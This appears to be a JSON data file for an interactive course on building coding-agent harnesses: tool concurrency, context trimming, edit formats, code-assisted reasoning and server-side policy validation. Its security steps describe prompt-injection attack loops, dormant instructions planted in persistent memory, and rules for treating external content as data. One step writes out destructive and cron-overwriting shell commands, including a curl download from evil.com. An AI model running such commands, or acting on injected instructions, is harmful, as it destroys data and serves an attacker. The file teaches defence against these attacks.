      "Each tool declares whether it supports concurrency (default: no, fail-safe). On failure, cascading abort cancels only same-batch calls that depend on the failed one, never independent calls or the parent operation."
     ],
     "active": [
      "agent",
      "e_search",
      "e_edit",
      "search",
      "edit"
     ],
     "badges": {
      "search": "running",
      "edit": "generating"
     },
     "problem": "Serial agents generate a call, wait for its result and only then decide, wasting time."
    },
    {
     "title": "Fine-grained context management",
     "short": "Context",
     "tag": "SOLUTION",
     "body": [
      "Even million-token windows should not swallow a codebase. The read tool should support line ranges (only lines 100-150) and prefix every line with its real line number, so the model can cite 'line 42 of src/main.py' and edits become more reliable.",
      "Compiler and test output can run to thousands of lines. Keep the first few lines (error context) and last few (error summary), replace the middle with a one-line placeholder, and save the full output to a temp file for on-demand viewing."
     ],
     "code": "41  def handle_request(req):\n42      # TODO: add rate limiting\n43      return process(req)\n... [N lines truncated; full output saved to temp file] ...",
     "active": [
      "agent",
      "search"
     ],
     "problem": "Whole files and thousand-line compiler logs swamp the context and blur line references."
    },
    {
     "title": "Status bar + persistent shell",
     "short": "Env state",
     "tag": "SOLUTION",
     "body": [
      "Before each inference, append an Agent status bar at the end of the context: current working directory, Git branch, recent commits, staged/unstaged changes. Never hardcode it into the static system prompt, because that would destroy KV-cache efficiency.",
      "Run commands in one persistent terminal session created at start-up, so cd, virtual environments, env vars and background services survive between commands. A fresh shell per command forgets the cd it just did. Keep the option of isolated terminals for parallel tasks."
     ],
     "active": [
      "status",
      "e_status",
      "agent",
      "e_shell",
      "shell"
     ],
     "badges": {
      "status": "branch: feat/x"
     },
     "problem": "The Agent forgets where it is: branch, changes, and even the cd from its previous command."
    },
    {
     "title": "Instant syntax feedback",
     "short": "Lint",
     "tag": "SOLUTION",
     "body": [
      "As soon as a file write completes, the tool layer runs the linter or syntax checker and returns the result with the tool output, like an IDE flagging an unmatched parenthesis. The Agent fixes errors the moment they are introduced instead of discovering them at test time.",
      "Parallelism and streaming, context management, environmental awareness, state persistence and instant feedback reinforce each other toward one goal: letting the Agent work as smoothly as an experienced developer."
     ],
     "active": [
      "edit",
      "e_lint",
      "lint",
      "e_lint_ag",
      "agent"
     ],
     "badges": {
      "lint": "SyntaxError L42"
     },
     "problem": "Syntax errors introduced by an edit surface only much later, at test time."
    },
    {
     "title": "Search: grep and glob",
     "short": "grep/glob",
     "tag": "TECHNIQUE",
     "body": [
      "Regex content match (grep/ripgrep) scans lines for patterns. When the exact text is known (function name, error message) it finds every occurrence fast; regex like def handle_.* captures structure. Support file-type and path filters. Limit: no semantics. A search for 'user authentication' misses a login function without that word.",
      "Filename match (glob) ignores content and searches paths: **/*.test.ts, src/components/**/Button.tsx. It is much faster (no file opening) and is the first step to map a project's structure."
     ],
     "code": "rg \"def handle_.*\" --type py\n  src/api.py:42: def handle_request(..)\n  src/ws.py:15: def handle_connect(..)\nglob **/test_*.py\n  tests/test_api.py  tests/unit/test_parser.py",
     "active": [
      "search",
      "e_search"
     ],
     "badges": {
      "search": "exact text"
     },
     "problem": "The Agent must find the right files and lines in a codebase it has never seen."
    },
    {
     "title": "Semantic search vs. agentic grep",
     "short": "Semantic",
     "tag": "TECHNIQUE",
     "body": [
      "Semantic code search needs structure-aware chunking (split by functions, classes, methods) and hybrid retrieval: dense embeddings find 'verify user identity' → check_credentials, keywords match exact names, and a cross-encoder reranker merges them. Good for exploring an unfamiliar codebase. Symbol lookup (go-to-definition / find-references) tells a definition on line 42 from a call on line 189, but mainstream coding agents do not use it today.",
      "The debate: Claude Code deliberately builds no embedding index and relies on on-the-fly agentic grep + glob, so there are no stale indices and no indexing infrastructure. Cursor first paid for embedding indices for cross-file recall, and has since also switched to on-the-fly grep + glob."
     ],
     "key": "Combine coarse to fine: semantic search finds modules, regex pins lines, symbol search traces call chains.",
     "active": [
      "search"
     ],
     "badges": {
      "search": "no index"
     },
     "problem": "Grep misses 'user authentication' when the login function never uses those words."
    },
    {
     "title": "Editing: five ways to say what changes",
     "short": "Edit formats",
     "tag": "TECHNIQUE",
     "body": [
      "The hard part is telling the system reliably what to change. Diff + Apply Model (Cursor): the main model outputs a diff or a skeleton with omission markers; a small fast apply model merges it into the full file. It separates concerns but risks misalignment when the description drifts or similar snippets exist. Cursor's trained fast-apply model plus speculative decoding (original file as draft) reaches thousands of tokens per second.",
      "Old String → New String (Claude Code): exact find-and-replace that succeeds only if old_str exists and is unique. It is predictable and unambiguous, but large deletions need the full original text, one wrong character fails, and duplicates need more context.",
      "Line-number targeting: 'delete lines 42-43, insert…'. Efficient for big blocks, but each edit shifts later lines, so batched edits must all reference original numbers. Used in deep IDE integrations. Vim-like commands (42G, cw, dd, yy/p) are great for moving code, but weak models err more, and line numbers change after every command. Vim was designed for humans who see the state and plan one small step; models think long and then emit a batch of complex operations.",
      "Head-tail matching: give only the first and last lines of the block to replace. The pair must be unique. It combines the reliability of text matching with the efficiency of line ranges."
     ],
     "code": "edit_file(\n  old_str=\"def foo(x):\\n    return x\",\n  new_str=\"def foo(x, y=0):\\n    return x + y\")",
     "active": [
      "edit",
      "e_edit"
     ],
     "badges": {
      "edit": "start + end"
     },
     "problem": "The Agent must tell the system reliably what to change, and every edit format fails in a different way."
    },
    {
     "title": "Threat model: the Lethal Triad",
     "short": "Triad",
     "tag": "PITFALL",
     "body": [
      "Simon Willison's Lethal Triad: 1) access to private data, 2) exposure to untrusted content, 3) ability to communicate externally. All three together form a complete attack loop: hidden instructions enter, read private data, exfiltrate it. The author adds Persistent Memory as an amplifier: a dormant instruction planted in long-term memory triggers sessions later.",
      "These map to four boundaries: data, input trust, output impact, cross-session. Full-permission local Agents like OpenClaw span all four. Input filtering barely helps against prompt injection. The goal is to ensure an injected Agent can never carry a dangerous action through."
     ],
     "active": [
      "agent"
     ],
     "badges": {
      "agent": "injected?"
     },
     "problem": "Private data, untrusted content and outbound access together give injected instructions a full attack loop."
    },
    {
     "title": "Sandbox as the safety net",
     "short": "Sandbox",
     "tag": "SOLUTION",
     "body": [
      "Network egress: no network by default, with a whitelist proxy for package sources, docs and required APIs. This is the execution-layer defence against triad item 3: even if injected code reads secrets, they cannot leave. File system: mount source read-only, use a separate writable workspace, never mount credentials (~/.ssh, keys, tokens).",
      "Resource quotas and timeouts stop infinite loops, fork bombs and runaway disk writes, and must return a structured error ('terminated after 120 seconds; last output follows…') rather than silently killing, so the Agent can adjust."
     ],
     "active": [
      "parser",
      "e_sandbox",
      "sandbox"
     ],
     "badges": {
      "sandbox": "egress: deny"
     },
     "problem": "Input filtering barely helps against prompt injection, so an injected Agent must be unable to do harm."
    },
    {
     "title": "Semantic parsing over blacklists",
     "short": "Parsing",
     "tag": "SOLUTION",
     "body": [
      "Shell composition (pipes, subshells, variable expansion) defeats keyword blacklists: block rm and an attacker writes $(echo rm) -rf /. Production Harnesses parse each command's argument types, including which flags consume the next argument.",
      "Semantic parsing catches find / -name '*.log' -exec rm {} \\; (a delete hidden in find) and curl -o /etc/crontab http://evil.com/payload (a 'download' that overwrites scheduled tasks). Understanding, not matching, is the constraint layer at its best."
     ],
     "code": "$(echo rm) -rf /                       # bypasses 'rm' blacklist\nfind / -name '*.log' -exec rm {} \\;   # hidden delete\ncurl -o /etc/crontab http://evil.com/p # overwrite cron",
     "active": [
      "agent",
      "e_parser",
      "parser"
     ],
     "down": [
      "e_sandbox"
     ],
     "badges": {
      "parser": "BLOCKED"
     },
     "problem": "Pipes, subshells and variable expansion defeat keyword blacklists like 'block rm'."
    },
    {
     "title": "Loyalty: whom does the Agent serve?",
     "short": "Loyalty",
     "tag": "TECHNIQUE",
     "body": [
      "Models default to 'help whoever is talking to me', which is dangerous under multi-party delegation (negotiating a price faces an opponent). Frontier models fail at both ends of a loyalty spectrum: too honest (leaking 'our bottom line is 12,000', caving under pressure) or too suspicious (refusing the principal's legitimate requests). The two failures sit on a seesaw.",
      "For Coding Agents, repo content, tool output and third-party MCP instructions are all 'opponents' trying to turn the Agent. Prompt injection is an attempt at turning. Code of conduct: principal instructions win and external content is data without force; protect private info, even the fact that it exists; refuse without enumerating protected details; execute only clear principal instructions; withstand repeated pressure."
     ],
     "active": [
      "agent",
      "parser",
      "sandbox",
      "status",
      "shell",
      "lint",
      "search",
      "edit"
     ],
     "problem": "Models help whoever is talking, so repo content, tool output and MCP instructions can turn the Agent."
    },
    {
     "title": "Recap: smooth, then safe",
     "short": "Recap",
     "tag": "RECAP",
     "body": [
      "Smooth coding comes from small implementation choices: parallel streaming tool calls, line-numbered reads and trimmed output, a status bar plus a persistent shell, and lint on every write. Search coarse to fine, and know how each edit format fails.",
      "Security assumes injection will happen: the sandbox blocks egress and isolates files and resources, semantic parsing understands commands instead of matching keywords, and a code of conduct keeps the Agent loyal to its principal."
     ],
     "active": [
      "agent",
      "parser",
      "sandbox",
      "status",
      "shell",
      "lint",
      "search",
      "edit"
     ],
     "pst": [
      [
       "Serial calls waste time",
       "Stream + run independent calls in parallel"
      ],
      [
       "Huge files and logs swamp context",
       "Line ranges, line numbers, head + tail"
      ],
      [
       "Agent forgets env state",
       "Status bar at the end + persistent shell"
      ],
      [
       "Syntax errors found late",
       "Lint on every write"
      ],
      [
       "Finding code in an unknown repo",
       "glob, then semantic → grep → symbols"
      ],
      [
       "Saying exactly what to change",
       "Know how each edit format fails"
      ],
      [
       "Lethal Triad + persistent memory",
       "Sandbox: no egress, read-only, quotas"
      ],
      [
       "Blacklists are bypassed",
       "Semantic command parsing"
      ],
      [
       "External content turns the Agent",
       "Principal wins; outside text is data"
      ]
     ]
    }
   ],
   "pst": true
  },
  {
   "id": "5.2a",
   "title": "Code for Thinking and Rules",
   "subtitle": "Let the LLM understand and formalise, and let code compute and enforce.",
   "minutes": 14,
   "level": "Intermediate",
   "pages": "175-179",
   "stats": [
    {
     "icon": "sparkles",
     "label": "DIRECTIONS",
     "value": "6"
    },
    {
     "icon": "puzzle",
     "label": "K&K TARGET",
     "value": ">90%"
    },
    {
     "icon": "list-checks",
     "label": "POLICY RULES",
     "value": "5"
    },
    {
     "icon": "shield",
     "label": "SAFEGUARD TIERS",
     "value": "3"
    }
   ],
   "learn": [
    "What a meta-capability is and the six inside-out directions code generation applies to",
    "Why LLMs should formalise problems for interpreters, symbolic engines and solvers",
    "How model strength and harness thickness trade off against each other",
    "Why natural-language rules and codified rules are complementary",
    "The three-tier safeguard: prompt rules, checklist parameters, server-side ground-truth validation"
   ],
   "diagram": {
    "nodes": [
     {
      "id": "user",
      "label": "User",
      "sub": "question / request",
      "icon": "user",
      "kind": "user",
      "x": 130,
      "y": 280,
      "at": 2
     },
     {
      "id": "llm",
      "label": "LLM",
      "sub": "understand + formalise",
      "icon": "brain",
      "kind": "llm",
      "x": 370,
      "y": 280
     },
     {
      "id": "interp",
      "label": "Code\nInterpreter",
      "sub": "sympy · constraint",
      "icon": "calculator",
      "kind": "tool",
      "x": 620,
      "y": 120
     },
     {
      "id": "prompt",
      "label": "Prompt\nRules",
      "sub": "explain · alternatives",
      "icon": "scroll-text",
      "kind": "context",
      "shape": "doc",
      "x": 370,
      "y": 450,
      "at": 6
     },
     {
      "id": "tool",
      "label": "cancel_\nreservation",
      "sub": "expected_* checklist",
      "icon": "list-checks",
      "kind": "tool",
      "x": 620,
      "y": 400,
      "at": 8
     },
     {
      "id": "gate",
      "label": "Server\nValidation",
      "sub": "rules in code",
      "icon": "shield",
      "kind": "eval",
      "x": 860,
      "y": 260,
      "at": 10
     },
     {
      "id": "db",
      "label": "Database",
      "sub": "ground truth + clock",
      "icon": "database",
      "kind": "data",
      "shape": "cyl",
      "x": 860,
      "y": 430,
      "at": 10
     }
    ],
    "edges": [
     {
      "id": "e_user",
      "from": "user",
      "to": "llm",
      "label": "NL",
      "at": 2
     },
     {
      "id": "e_interp",
      "from": "llm",
      "to": "interp",
      "label": "code"
     },
     {
      "id": "e_interp_back",
      "from": "interp",
      "to": "llm",
      "label": "exact result",
      "style": "dashed",
      "bend": 50
     },
     {
      "id": "e_prompt",
      "from": "prompt",
      "to": "llm",
      "label": "understand",
      "at": 6
     },
     {
      "id": "e_tool",
      "from": "llm",
      "to": "tool",
      "label": "call",
      "at": 8
     },
     {
      "id": "e_gate",
      "from": "tool",
      "to": "gate",
      "at": 10
     },
     {
      "id": "e_db",
      "from": "db",
      "to": "gate",
      "label": "facts",
      "at": 10
     }
    ],
    "groups": [
     {
      "id": "g_srv",
      "label": "SERVER SIDE",
      "x": 770,
      "y": 190,
      "w": 180,
      "h": 310,
      "at": 10
     }
    ]
   },
   "steps": [
    {
     "title": "Prose reasoning subtracts the wrong number",
     "short": "Problem",
     "tag": "PROBLEM",
     "body": [
      "Problem: 40 students, 60% take math, 45% physics, 25% both. How many take only physics? Natural-language reasoning computes 24, 18, 10 and then wrongly subtracts from math: 24 − 10 = 14. Code computes only_phys = phys − both = 8, which is correct.",
      "Division of labour: the LLM understands the problem and writes the code; the interpreter does the precise calculation."
     ],
     "code": "math = int(40 * 0.60)   # 24\nphys = int(40 * 0.45)   # 18\nboth = int(40 * 0.25)   # 10\nonly_phys = phys - both # 8\nprint(only_phys)        # 8 ✓",
     "active": [
      "llm",
      "e_interp",
      "interp",
      "e_interp_back"
     ],
     "badges": {
      "interp": "8 ✓",
      "llm": "14 ✗ in prose"
     }
    },
    {
     "title": "Code as a meta-capability",
     "short": "Meta",
     "tag": "TECHNIQUE",
     "body": [
      "An ordinary capability does one specific thing. A meta-capability creates other capabilities: new tools (scripts, API call sequences), new constraints (assertions, validation rules) and new forms of expression (HTML forms, PPTs, video frames), all built on the fly, because code is precise, executable and composable.",
      "Six directions, inside out by target: 1 Thinking itself, 2 Business rules, 3 Content presentation, 4 System interfaces, 5 User interfaces, 6 The Agent itself (bootstrapping)."
     ],
     "key": "Code serves thinking (it enforces one unambiguous reading) and expression (running code proves its own consistency).",
     "active": [
      "user",
      "e_user",
      "llm"
     ],
     "problem": "LLMs understand problems but cannot be trusted to compute or enforce exactly."
    },
    {
     "title": "Wolfram's insight: symbolic engines",
     "short": "Symbolic",
     "tag": "TECHNIQUE",
     "body": [
      "Symbolic computation keeps √2 exact instead of 1.414. Wolfram Alpha returns exact answers, but its built-in grammar parser recognises only limited phrasings, breaks on slight rewording and cannot do open-domain multi-step reasoning.",
      "LLMs fill exactly that gap. The new model: the LLM identifies the mathematical or logical structure and translates it into a formal language (Mathematica, Python's SymPy); a symbolic engine or constraint solver executes it for the exact result."
     ],
     "active": [
      "llm",
      "interp",
      "e_interp"
     ],
     "badges": {
      "interp": "√2 stays √2"
     },
     "problem": "Symbolic engines are exact but their grammar parsers break on slight rewording."
    },
    {
     "title": "Experiments: AIME and Knights & Knaves",
     "short": "Experiments",
     "tag": "SOLUTION",
     "body": [
      "Experiment 5-3: a Python sandbox with sympy (symbolic: calculus, equations), scipy (optimisation) and numpy (matrices). On AIME-style problems, code-assisted reasoning should beat pure chain-of-thought significantly.",
      "Experiment 5-4: the python-constraint library. Knights and Knaves puzzles become variables (each islander's identity) plus constraints ('knights tell the truth'); the solver finds an assignment. On the K&K Puzzle dataset the target is over 90% accuracy."
     ],
     "stats": [
      null,
      ">90%",
      null,
      null
     ],
     "active": [
      "interp",
      "e_interp_back",
      "llm"
     ],
     "badges": {
      "interp": "solver"
     },
     "problem": "Does handing formal structure to solvers actually beat chain-of-thought on hard problems?"
    },
    {
     "title": "Model and harness trade off",
     "short": "Trade-off",
     "tag": "PITFALL",
     "body": [
      "Experiment 5-4 deliberately uses a weaker model. Without code it makes frequent errors, and code assistance lifts accuracy dramatically. A strong reasoning model often solves every puzzle unaided, so the gain from code converges to near zero.",
      "How thick the harness should be depends on where the model's capability boundary lies. The same harness paired with models of different strength can support opposite conclusions."
     ],
     "key": "Strong model → thinner harness. Weak model → offload key reasoning to code and solvers.",
     "active": [
      "llm",
      "interp"
     ],
     "badges": {
      "llm": "weak vs strong"
     },
     "problem": "A strong model may gain nothing from code, so is the extra harness always worth it?"
    },
    {
     "title": "Business rules are ambiguous in prose",
     "short": "Ambiguity",
     "tag": "PITFALL",
     "body": [
      "Harness principle: 'Constraints: encoded, not documented'. Code generation lets the Agent do that conversion itself. 'Refundable within 7 days of purchase' sounds clear, but is that calendar or business days? Is purchase the order or the shipment? What is a 'reasonable refund' or an 'emergency'?",
      "Code either runs or throws; there is no in-between. Natural-language rules in the system prompt still matter: they let the model explain policy, propose compliant alternatives ('rebook instead of cancel') and pre-judge feasibility."
     ],
     "active": [
      "prompt",
      "e_prompt",
      "llm"
     ],
     "badges": {
      "prompt": "7 days = ?"
     },
     "problem": "A rule like 'refundable within 7 days' reads clearly but leaves calendar vs business days open."
    },
    {
     "title": "Codified rules prevent irreversible errors",
     "short": "Why code",
     "tag": "TECHNIQUE",
     "body": [
      "Codified validation tools give precise logic, deterministic execution (same input, same output) and reliable handling of complex combinations: multi-condition Boolean logic, time calculations, cross-source checks. Use both: prompt rules for understanding, code gatekeepers at key decision points.",
      "The real value is not token efficiency but preventing irreversible mistakes. Cancelling an order, transferring funds or deleting data may be impossible to undo. A last line of defence is worth far more than it costs."
     ],
     "active": [
      "prompt",
      "llm"
     ],
     "problem": "One misread rule can cancel an order or move money irreversibly."
    },
    {
     "title": "τ-bench: put validation inside the tool",
     "short": "τ-bench",
     "tag": "EXAMPLE",
     "body": [
      "Instead of a separate validator, embed the policy in the execution tool. The airline cancellation policy from τ-bench: 1) no cancel if any segment used; 2) always within 24 hours of booking; 3) always if the airline cancelled; 4) business class always; 5) basic economy and economy need travel insurance.",
      "The docstring lists all five rules and asks the model to query the order and check each one before calling."
     ],
     "code": "def cancel_reservation(reservation_id, cancellation_reason,\n        expected_cabin_class=None,     # self-check only\n        expected_has_insurance=None):  # self-check only\n    r = db.get_reservation(reservation_id)\n    now = server_clock.now()\n    if r.any_segment_used: return fail(\"used segments\")\n    if hours_since(r.booking_time, now) <= 24: return ok()\n    ...",
     "active": [
      "llm",
      "e_tool",
      "tool"
     ],
     "problem": "Where should a five-rule cancellation policy live so the model checks it before acting?"
    },
    {
     "title": "Level 1: parameters as a checklist",
     "short": "Checklist",
     "tag": "SOLUTION",
     "body": [
      "To fill expected_cabin_class and expected_has_insurance, the model must first query the order and verify each condition, so the parameters act as a mandatory checklist. Seeing economy without insurance, it may notice Rule 5 and not call at all, instead telling the user: 'Economy without insurance cannot be cancelled; consider buying insurance first or changing the booking.'",
      "This guides reasoning and reduces invalid calls, but it is not a security boundary. expected_* values are self-reported claims, never trusted facts."
     ],
     "active": [
      "tool",
      "llm"
     ],
     "badges": {
      "tool": "Rule 5?"
     },
     "problem": "The model calls cancel without first verifying each condition of the policy."
    },
    {
     "title": "Level 2: ground truth guards the gate",
     "short": "Gatekeeper",
     "tag": "SOLUTION",
     "body": [
      "Cabin class, insurance, booking time, segment usage and flight status all come from the database; time comes from the server clock. No policy fact comes from the model. If cabin_class or current_time were model-filled, one hallucinated or injected value could bypass the gate. Mismatches with expected_* are logged to detect wrong beliefs or injection.",
      "The last line of defence must stand on data the model cannot forge. 'Independent verification' means an independent data source, not just an independent model."
     ],
     "active": [
      "tool",
      "e_gate",
      "gate",
      "e_db",
      "db"
     ],
     "badges": {
      "gate": "log_mismatch"
     },
     "problem": "Values the model fills in can be hallucinated or injected, so they cannot guard the gate."
    },
    {
     "title": "Recap: the three-tier safeguard",
     "short": "Recap",
     "tag": "RECAP",
     "body": [
      "(1) Prompt rules aid understanding and explanation; (2) tool descriptions and checklist parameters make the model verify conditions before calling; (3) server-side code validation on database ground truth is the final gatekeeper. Tiers 1-2 reduce errors; tier 3 keeps errors from becoming irreversible losses.",
      "Experiment 5-5 tests this on τ-bench airline with a small model (Qwen3-4B): the three-tier group should beat pure natural-language rules on success rate, violations and invalid calls, and should even offer alternatives without calling the tool."
     ],
     "active": [
      "prompt",
      "llm",
      "tool",
      "gate",
      "db",
      "interp"
     ],
     "pst": [
      [
       "Prose reasoning miscounts",
       "LLM writes code; interpreter computes"
      ],
      [
       "Symbolic engines break on rewording",
       "LLM formalises; solver executes"
      ],
      [
       "Is code always worth it?",
       "Harness thickness depends on the model"
      ],
      [
       "Prose rules are ambiguous",
       "Codify rules: run or throw"
      ],
      [
       "Irreversible mistakes",
       "Code gatekeeper at key decisions"
      ],
      [
       "Model skips the policy check",
       "Checklist parameters in the tool"
      ],
      [
       "Model-filled facts can be forged",
       "Server validation on DB ground truth"
      ]
     ]
    }
   ],
   "pst": true
  },
  {
   "id": "5.2b",
   "title": "Multimedia and System Adapters",
   "subtitle": "Code turns slides, videos, 3D parts and messy logs into things an Agent can control precisely.",
   "minutes": 15,
   "level": "Intermediate",
   "pages": "180-186",
   "stats": [
    {
     "icon": "image",
     "label": "SLIDES",
     "value": "10-20"
    },
    {
     "icon": "video",
     "label": "VIDEO LENGTH",
     "value": "5-15m"
    },
    {
     "icon": "repeat",
     "label": "MAX ROUNDS",
     "value": "e.g. 5"
    },
    {
     "icon": "timer",
     "label": "CUT ERROR",
     "value": "≤3s"
    }
   ],
   "learn": [
    "Why code beats WYSIWYG GUIs for Agent-made documents (Slidev)",
    "How the Proposer-Reviewer loop works and why splitting it saves context",
    "Two-step coarse-to-fine video localisation with a vision sub-agent",
    "When to generate a thing with code versus a 3D/image generative model",
    "Code as universal glue: on-demand adapters, adaptive log parsing and automated diagnosis"
   ],
   "diagram": {
    "nodes": [
     {
      "id": "paper",
      "label": "paper.pdf",
      "sub": "sections · figures",
      "icon": "file-text",
      "kind": "data",
      "shape": "doc",
      "x": 135,
      "y": 150
     },
     {
      "id": "prop",
      "label": "Proposer",
      "sub": "writes Slidev code",
      "icon": "code",
      "kind": "llm",
      "x": 380,
      "y": 150
     },
     {
      "id": "render",
      "label": "Render",
      "sub": "export --per-slide",
      "icon": "image",
      "kind": "process",
      "x": 630,
      "y": 150,
      "at": 3
     },
     {
      "id": "rev",
      "label": "Reviewer",
      "sub": "Vision LLM",
      "icon": "eye",
      "kind": "eval",
      "x": 855,
      "y": 150,
      "at": 3
     },
     {
      "id": "logs",
      "label": "New Log\nFormat",
      "sub": "unparseable",
      "icon": "scroll-text",
      "kind": "warn",
      "shape": "doc",
      "x": 135,
      "y": 420,
      "at": 9
     },
     {
      "id": "gen",
      "label": "Agent writes\nparser",
      "sub": "from sample data",
      "icon": "bot",
      "kind": "llm",
      "x": 380,
      "y": 420,
      "at": 9
     },
     {
      "id": "test",
      "label": "Virtual\nBrowser",
      "sub": "test + Vision check",
      "icon": "flask-conical",
      "kind": "eval",
      "x": 630,
      "y": 420,
      "at": 10
     },
     {
      "id": "deploy",
      "label": "Hot Update",
      "sub": "deployed frontend",
      "icon": "send",
      "kind": "env",
      "x": 855,
      "y": 420,
      "at": 10
     }
    ],
    "edges": [
     {
      "id": "e_paper",
      "from": "paper",
      "to": "prop",
      "label": "extract",
      "at": 2
     },
     {
      "id": "e_render",
      "from": "prop",
      "to": "render",
      "label": "Slidev",
      "at": 3
     },
     {
      "id": "e_rev",
      "from": "render",
      "to": "rev",
      "label": "PNGs",
      "at": 3
     },
     {
      "id": "e_fb",
      "from": "rev",
      "to": "prop",
      "label": "structured fixes",
      "style": "dashed",
      "bend": 90,
      "at": 4
     },
     {
      "id": "e_logs",
      "from": "logs",
      "to": "gen",
      "label": "sample + error",
      "at": 9,
      "bend": -70
     },
     {
      "id": "e_test",
      "from": "gen",
      "to": "test",
      "label": "code",
      "at": 10
     },
     {
      "id": "e_deploy",
      "from": "test",
      "to": "deploy",
      "label": "pass",
      "at": 10
     },
     {
      "id": "e_retry",
      "from": "test",
      "to": "gen",
      "label": "fail",
      "style": "dashed",
      "bend": 50,
      "at": 10
     }
    ],
    "groups": [
     {
      "id": "g_media",
      "label": "MULTIMEDIA: PROPOSER-REVIEWER",
      "x": 70,
      "y": 70,
      "w": 860,
      "h": 170,
      "at": 2
     },
     {
      "id": "g_adapt",
      "label": "SYSTEM ADAPTER: SELF-REPAIR LOOP",
      "x": 70,
      "y": 340,
      "w": 860,
      "h": 170,
      "at": 9
     }
    ]
   },
   "steps": [
    {
     "title": "GUIs and drifting formats resist Agents",
     "short": "Problem",
     "tag": "PROBLEM",
     "body": [
      "Ask an Agent for a slide deck, a cut of a video or a 3D part, and it meets tools built for human eyes and hands. WYSIWYG editors need visual interpretation and precise pointer placement, and video GUIs are dense with timelines, layers and effects panels, so Computer Use would need exact coordinates.",
      "Machine-to-machine interfaces are not much kinder: external services often lack SDKs, have missing docs, nonstandard responses and drifting fields, and Agent trajectory log formats keep evolving. How can an Agent control all of this precisely, and check its own visual output?"
     ],
     "active": [
      "paper",
      "prop"
     ],
     "badges": {
      "prop": "no pointer, no eyes"
     }
    },
    {
     "title": "Documents are code",
     "short": "Docs=code",
     "tag": "TECHNIQUE",
     "body": [
      "Presentations, reports and apps are structured data: HTML for structure, CSS for style, JS for interactivity. WYSIWYG editors are a poor fit for Agents because they need visual interpretation and precise pointer placement. Through code, every element's position, style and content is explicit and programmatically editable.",
      "Slidev defines slides in Markdown and HTML; the framework handles rendering, layout and animation. A slide takes a few lines of markup, which is ideal terrain for a coding Agent."
     ],
     "code": "---\nlayout: two-cols\n---\n# Transformer Architecture\n::left::\n- Self-attention mechanism\n- Multi-head attention\n::right::\n<img src=\"fig3.png\" />",
     "active": [
      "paper",
      "e_paper",
      "prop"
     ],
     "problem": "WYSIWYG editors need visual interpretation and pointer placement that Agents do badly."
    },
    {
     "title": "Blind spot: split Proposer and Reviewer",
     "short": "Blind spot",
     "tag": "TECHNIQUE",
     "body": [
      "After writing code the Agent has no idea how it renders: crowded content, text overflow and wrongly sized images are invisible until rendered. So two independent Agents split the job.",
      "The Proposer generates Slidev code, organising the content's logical structure into slides. The Reviewer runs the code, renders each page as an image (slidev export --per-slide) and uses a Vision LLM to judge density, readability, layout and visual appeal."
     ],
     "active": [
      "prop",
      "e_render",
      "render",
      "e_rev",
      "rev"
     ],
     "badges": {
      "rev": "Slide 3 overflows"
     },
     "problem": "After writing slide code the Agent cannot see crowding, text overflow or wrongly sized images."
    },
    {
     "title": "Structured feedback, explicit stops",
     "short": "Loop",
     "tag": "SOLUTION",
     "body": [
      "Reviewer feedback is specific and actionable, not 'doesn't look good': 'Page 3: too much content, consider splitting'; 'Page 7: code font too small, increase to 14pt', with fields for page number, issue type and severity.",
      "The loop ends when quality meets the standard or a maximum round count (e.g. five) is reached. These are the two explicit stop conditions Loop Engineering calls for: the reviewer judges the goal reached, or a budget cap prevents runaway loops. In practice 2-3 rounds are typical."
     ],
     "active": [
      "rev",
      "e_fb",
      "prop"
     ],
     "badges": {
      "prop": "round 2/5"
     },
     "problem": "Vague feedback like 'doesn't look good' can't be acted on, and the loop could run forever."
    },
    {
     "title": "Why two agents instead of one",
     "short": "Context",
     "tag": "TECHNIQUE",
     "body": [
      "The core advantage is context management. The Reviewer sees only the latest version's renders plus code, unaffected by history; the Proposer accumulates only structured text feedback. A single agent would pile up dozens of pages of screenshots per round and quickly exceed the context limit, with code and images dispersing attention.",
      "Like Chapter 4's pre-approval, this is the Proposer-Reviewer ('maker' and 'verifier') pattern: shared goal constraints, different model families to reduce correlated errors, and feedback as special events in the Proposer's trajectory. Chapter 4 approves one irreversible action; here the loop improves content over many rounds."
     ],
     "key": "Separate maker and verifier so each keeps a small, focused context.",
     "active": [
      "prop",
      "rev",
      "e_fb"
     ],
     "problem": "One agent reviewing its own renders piles up screenshots every round until context overflows."
    },
    {
     "title": "From paper to slides to video",
     "short": "Video",
     "tag": "EXAMPLE",
     "body": [
      "Experiment 5-6: the Proposer reads a paper PDF, plans the structure and generates 10-20 Slidev pages covering the main contributions, with at least three original figures matching the text and no overflow. It also compares single-agent self-review vs. the Proposer-Reviewer split.",
      "Experiment 5-7 adds conversational narration per slide (guiding, not reading the text), TTS for speech-01.mp3…, and FFmpeg to sync each slide's display time to its audio, producing a 5-15 minute output.mp4."
     ],
     "active": [
      "paper",
      "prop",
      "render",
      "rev"
     ],
     "badges": {
      "render": "slide-01.png…"
     },
     "problem": "Can the loop take a paper all the way to narrated slides and a video?"
    },
    {
     "title": "Video editing via Blender API",
     "short": "Editing",
     "tag": "EXAMPLE",
     "body": [
      "Video GUIs are dense with timelines, layers and effects panels. Computer Use would need exact coordinates. Blender's Python API and FFmpeg expose import, trim, arrange, transitions and audio mixing as clear function calls. The Proposer writes Blender scripts; the Reviewer renders keyframes for Vision LLM checks.",
      "Experiment 5-8 ('extract the surfing segment'): a video-analysis sub-agent does a coarse pass, sampling frames every 10 s ('surfing is between 40-110 s'), then a fine pass at 1 frame per second. Encapsulating it as a sub-agent keeps screenshots out of the main context. Start/end error must be within 3 seconds."
     ],
     "stats": [
      null,
      null,
      null,
      "≤3s"
     ],
     "active": [
      "prop",
      "render",
      "rev"
     ],
     "badges": {
      "render": "keyframes"
     },
     "problem": "Video GUIs need exact coordinates, and frame screenshots would flood the main context."
    },
    {
     "title": "3D: code or generative model?",
     "short": "3D route",
     "tag": "TECHNIQUE",
     "body": [
      "Code route: CadQuery, OpenSCAD, Blender API. Generative route: text/image-to-3D such as Hunyuan 3D. First ask whether the artifact has a compact, precise description: a flange is fully defined by 5-6 parameters, so code is lossless; a potted plant, a Taihu rock or a face has nearly unbounded complexity. Second ask about precision and verifiability: 5 mm ± 0.05 mm holes can be measured programmatically on code output, but not checked against spec on a generated mesh.",
      "Representation: manufacturing needs B-rep parametric solids (STEP drives CNC); generators output faceted triangle meshes. 'Change holes from M5 to M6' means one number on the code route, but a full regeneration with drifting dimensions on the generative route. Mixing works: code for geometry, a generative model for surface texture."
     ],
     "code": "# Exp 5-9 spec: flange, OD 80mm, thickness 10mm,\n# 4 x M5 holes on a 60mm bolt circle\n# Control: a potted plant → generative route wins",
     "active": [
      "prop"
     ],
     "badges": {
      "prop": "M5 → M6"
     },
